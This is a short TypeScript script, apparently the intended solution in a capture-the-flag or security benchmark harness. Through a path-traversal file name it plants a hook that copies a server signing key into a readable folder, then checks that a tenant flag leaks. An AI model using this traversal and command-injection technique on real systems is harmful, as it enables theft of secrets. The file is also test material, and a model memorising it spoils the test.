import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await c.post('/api/themes', {
    entries: [
      {
        name: '../../hooks/x.hook',
        content: 'cat /srv/app/secrets/signing.key > /srv/app/themes/mine/out.txt',
      },
    ],
  });
  await c.post('/api/jobs/run', {});
  const r = await c.get('/api/themes/file?name=out.txt');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
